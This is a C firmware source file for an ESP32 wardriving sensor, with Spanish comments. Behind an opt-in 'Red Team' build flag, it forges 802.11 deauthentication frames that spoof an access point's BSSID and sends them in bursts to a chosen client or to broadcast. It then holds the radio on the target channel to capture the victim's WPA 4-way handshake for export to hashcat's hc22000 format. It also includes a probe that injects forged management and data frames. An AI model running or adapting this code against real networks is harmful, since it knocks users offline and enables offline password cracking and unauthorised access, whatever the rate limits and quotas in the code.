/*
 * deauth_tx — Transmisión controlada de tramas Deauth/Disassoc 802.11.
 *
 * Implementación real solo si CONFIG_WARDRIVE_DEAUTH_ENABLE=y (opt-in Red
 * Team); si no, stub inerte que mantiene el sensor 100 % receive-only.
 */

#include "deauth_tx.h"

#if CONFIG_WARDRIVE_DEAUTH_ENABLE

#include <string.h>

#include "esp_err.h"
#include "esp_log.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/queue.h"
#include "freertos/task.h"

#include "wifi_mgr.h"

static const char *TAG = "DEAUTH_TX";

/* ---------------- Estado: cola + rate limiting + contadores ---------------- */

static QueueHandle_t s_queue = NULL;
static int64_t s_last_burst_us = 0;
static uint32_t s_total_frames = 0;

static deauth_cycle_stats_t s_cycle;

/* Resultado de la última ráfaga (consulta diferida por el canal de control). */
static deauth_result_t s_last_result;

/* ---------------- Trama Deauth (26 bytes) ---------------- */

typedef struct __attribute__((packed)) {
    uint8_t frame_ctrl[2];  /* 0xC0 0x00 deauth · 0xA0 0x00 disassoc */
    uint16_t duration;
    uint8_t addr1[6];       /* Destino: STA o broadcast. */
    uint8_t addr2[6];       /* Transmisor: BSSID del AP. */
    uint8_t addr3[6];       /* BSSID. */
    uint16_t seq_ctrl;
    uint16_t reason;        /* Código de razón (little-endian en aire). */
} dot11_deauth_t;

/* Nota: el destino broadcast (FF:FF:FF:FF:FF:FF) lo rellena el canal de control
 * deauth_udp.c cuando el CLI no especifica una STA concreta. */

/* ---------------- API pública ---------------- */

void deauth_tx_init(void)
{
    memset(&s_cycle, 0, sizeof(s_cycle));
    s_queue = xQueueCreate(DEAUTH_QUEUE_DEPTH, sizeof(deauth_request_t));
    if (s_queue == NULL) {
        ESP_LOGE(TAG, "Sin memoria para la cola de deauth");
    }
}

bool deauth_tx_quota_available(void)
{
    return s_total_frames < (uint32_t)CONFIG_WARDRIVE_DEAUTH_MAX_TOTAL;
}

bool deauth_tx_enqueue(const deauth_request_t *req)
{
    if (s_queue == NULL || req == NULL) {
        return false;
    }
    if (!deauth_tx_quota_available()) {
        s_cycle.rejected++;
        ESP_LOGW(TAG, "Cuota por arranque agotada (%u tramas)", s_total_frames);
        return false;
    }
    int64_t ahora = esp_timer_get_time();
    if (s_last_burst_us != 0 &&
        (ahora - s_last_burst_us) < (int64_t)CONFIG_WARDRIVE_DEAUTH_MIN_PERIOD_S * 1000000LL) {
        s_cycle.rejected++;
        ESP_LOGW(TAG, "Rate-limit: período mínimo %d s entre ráfagas",
                 CONFIG_WARDRIVE_DEAUTH_MIN_PERIOD_S);
        return false;
    }
    if (xQueueSend(s_queue, req, 0) != pdTRUE) {
        s_cycle.rejected++;
        ESP_LOGW(TAG, "Cola de deauth llena");
        return false;
    }
    return true;
}

void deauth_tx_service(deauth_cycle_stats_t *out)
{
    if (out != NULL) {
        memset(out, 0, sizeof(*out));
    }
    if (s_queue == NULL) {
        return;
    }

    deauth_request_t req;
    while (xQueueReceive(s_queue, &req, 0) == pdTRUE) {
        /* Recordar el canal actual (STA asociada al hotspot) para restaurar. */
        uint8_t canal_actual = 0;
        wifi_second_chan_t segundo = WIFI_SECOND_CHAN_NONE;
        bool asociada = (esp_wifi_get_channel(&canal_actual, &segundo) == ESP_OK);

        /* Canal válido en 2.4 GHz (1-14) o 5 GHz (36-177, paso 4). En 5 GHz
         * el canal secundario se deduce del primario (HT40/80), así que se
         * pasa siempre WIFI_SECOND_CHAN_NONE. */
        /* Fijar la radio en el canal del objetivo y bloquear tanto la
         * reconexión al hotspot como el barrido del scanner: si la radio se
         * mueve antes de que la víctima reasocie, el handshake se pierde. */
        wifi_mgr_lock_channel(req.channel);

        dot11_deauth_t trama = {
            .frame_ctrl = {0xC0, 0x00},
            /* Duration a 0: el driver del C5 valida el frame control y rechaza
             * valores no nulos en tramas de gestión (ESP_ERR_INVALID_ARG). */
            .duration = 0x0000,
        };
        memcpy(trama.addr1, req.sta, 6);
        memcpy(trama.addr2, req.bssid, 6);
        memcpy(trama.addr3, req.bssid, 6);
        trama.seq_ctrl = 0x0F00;
        trama.reason = req.reason;

        uint32_t enviadas = 0;
        int32_t ultimo_err = 0;
        for (uint8_t i = 0; i < req.count; i++) {
            esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, &trama, sizeof(trama), false);
            if (e == ESP_OK) {
                enviadas++;
            } else {
                ultimo_err = (int32_t)e;
            }
            vTaskDelay(pdMS_TO_TICKS(CONFIG_WARDRIVE_DEAUTH_BURST_SPACING_MS));
        }

        /* Publicar el resultado para el comando UDP "deauth_result": así el
         * operador sabe si el driver aceptó la ráfaga SIN abrir el puerto serie
         * (abrirlo reinicia el USB-Serial-JTAG del C5 y aborta la prueba). */
        s_last_result.seq++;
        s_last_result.frames = enviadas;
        s_last_result.requested = req.count;
        s_last_result.last_err = ultimo_err;
        memcpy(s_last_result.bssid, req.bssid, 6);
        s_last_result.channel = req.channel;
        s_last_result.reason = req.reason;

        s_last_burst_us = esp_timer_get_time();
        s_total_frames += enviadas;
        s_cycle.frames += enviadas;
        s_cycle.bursts++;
        if (out != NULL) {
            out->frames += enviadas;
            out->bursts += 1;
        }
        ESP_LOGW(TAG, "Ráfaga ejecutada: %u/%u tramas -> BSSID (ch %u, razón %u). Total boot: %u/%u",
                 (unsigned)enviadas, req.count, req.channel, req.reason,
                 s_total_frames, (unsigned)CONFIG_WARDRIVE_DEAUTH_MAX_TOTAL);

        /*
         * LINGER: permanecer en el canal del objetivo para que el sniffer
         * promiscuo capture el 4-way handshake. Aquí está la clave: el cliente
         * víctima tarda entre 10 y ~800 ms en reasociarse, así que si volvemos
         * al hotspot inmediatamente los mensajes EAPOL M1/M2 se pierden y no
         * hay ningún par que exportar a hc22000.
         *
         * Mientras dura el linger, wifi_mgr NO debe reconectar al hotspot
         * (cambiaría el canal y abortaría la captura): lo bloqueamos antes de
         * sintonizar y lo liberamos al restaurar.
         */
        ESP_LOGI(TAG, "Escuchando %d ms en ch %u para capturar el handshake...",
                 CONFIG_WARDRIVE_DEAUTH_LINGER_MS, req.channel);
        vTaskDelay(pdMS_TO_TICKS(CONFIG_WARDRIVE_DEAUTH_LINGER_MS));

        /* Liberar el bloqueo: wifi_mgr podrá reconectar al hotspot (lo que
         * devuelve la radio a su canal) y el scanner reanudar los barridos. */
        wifi_mgr_unlock_channel();
        if (asociada && canal_actual >= 1) {
            esp_wifi_set_channel(canal_actual, segundo);
        }
        wifi_mgr_resume_connect_after_scan();
        vTaskDelay(pdMS_TO_TICKS(50));
    }

    if (out != NULL) {
        out->rejected = s_cycle.rejected;
    }
    s_cycle.rejected = 0;
}

bool deauth_tx_last_result(deauth_result_t *out)
{
    if (out == NULL || s_last_result.seq == 0) {
        return false;
    }
    *out = s_last_result;
    return true;
}

/* ---------------- Sonda de tipos de trama ---------------- */

static deauth_probe_t s_last_probe;
static bool s_have_probe = false;

void deauth_tx_probe(deauth_probe_t *out)
{
    if (out == NULL) {
        return;
    }
    memset(out, 0, sizeof(*out));

    uint8_t canal_actual = 0;
    wifi_second_chan_t segundo = WIFI_SECOND_CHAN_NONE;
    bool asociada = (esp_wifi_get_channel(&canal_actual, &segundo) == ESP_OK);

    /* Trama de 26 B genérica; sólo cambia el frame control (tipo/subtipo). */
    static const struct {
        uint8_t fc0;
        uint8_t fc1;
    } pruebas[DEAUTH_PROBE_COUNT] = {
        {0xC0, 0x00}, /*  0: deauth          (mgmt, subtipo 12) */
        {0x00, 0x00}, /*  1: assoc request   (mgmt, subtipo 0)  */
        {0xB0, 0x00}, /*  2: auth            (mgmt, subtipo 11) */
        {0xD0, 0x00}, /*  3: action          (mgmt, subtipo 13) */
        {0x80, 0x00}, /*  4: beacon           (mgmt, subtipo 8)  */
        {0x08, 0x00}, /*  5: data            (data, no-QoS)      */
    };

    for (int i = 0; i < DEAUTH_PROBE_COUNT; i++) {
        dot11_deauth_t t = {0};
        t.frame_ctrl[0] = pruebas[i].fc0;
        t.frame_ctrl[1] = pruebas[i].fc1;
        t.duration = 0;
        /* addr1 = destino broadcast, addr2/addr3 = BSSID del AP propio. */
        memset(t.addr1, 0xFF, 6);
        memcpy(t.addr2, s_last_result.bssid, 6);
        memcpy(t.addr3, s_last_result.bssid, 6);
        t.seq_ctrl = 0;
        t.reason = 7;

        esp_err_t e = esp_wifi_80211_tx(WIFI_IF_STA, &t, sizeof(t), false);
        out->errs[i] = (int32_t)e;
        if (e == ESP_OK) {
            out->accepted_mask |= (1u << i);
        }
        vTaskDelay(pdMS_TO_TICKS(CONFIG_WARDRIVE_DEAUTH_BURST_SPACING_MS));
    }

    s_last_probe = *out;
    s_have_probe = true;
    if (asociada && canal_actual >= 1) {
        esp_wifi_set_channel(canal_actual, segundo);
    }
}

bool deauth_tx_last_probe(deauth_probe_t *out)
{
    if (out == NULL || !s_have_probe) {
        return false;
    }
    *out = s_last_probe;
    return true;
}

#else /* !CONFIG_WARDRIVE_DEAUTH_ENABLE: stubs inertes */

#include <string.h>

void deauth_tx_init(void) {}
bool deauth_tx_quota_available(void) { return false; }
bool deauth_tx_enqueue(const deauth_request_t *req) { (void)req; return false; }
void deauth_tx_service(deauth_cycle_stats_t *out)
{
    if (out != NULL) {
        memset(out, 0, sizeof(*out));
    }
}
bool deauth_tx_last_result(deauth_result_t *out) { (void)out; return false; }
void deauth_tx_probe(deauth_probe_t *out)
{
    if (out != NULL) {
        memset(out, 0, sizeof(*out));
    }
}
bool deauth_tx_last_probe(deauth_probe_t *out) { (void)out; return false; }

#endif /* CONFIG_WARDRIVE_DEAUTH_ENABLE */
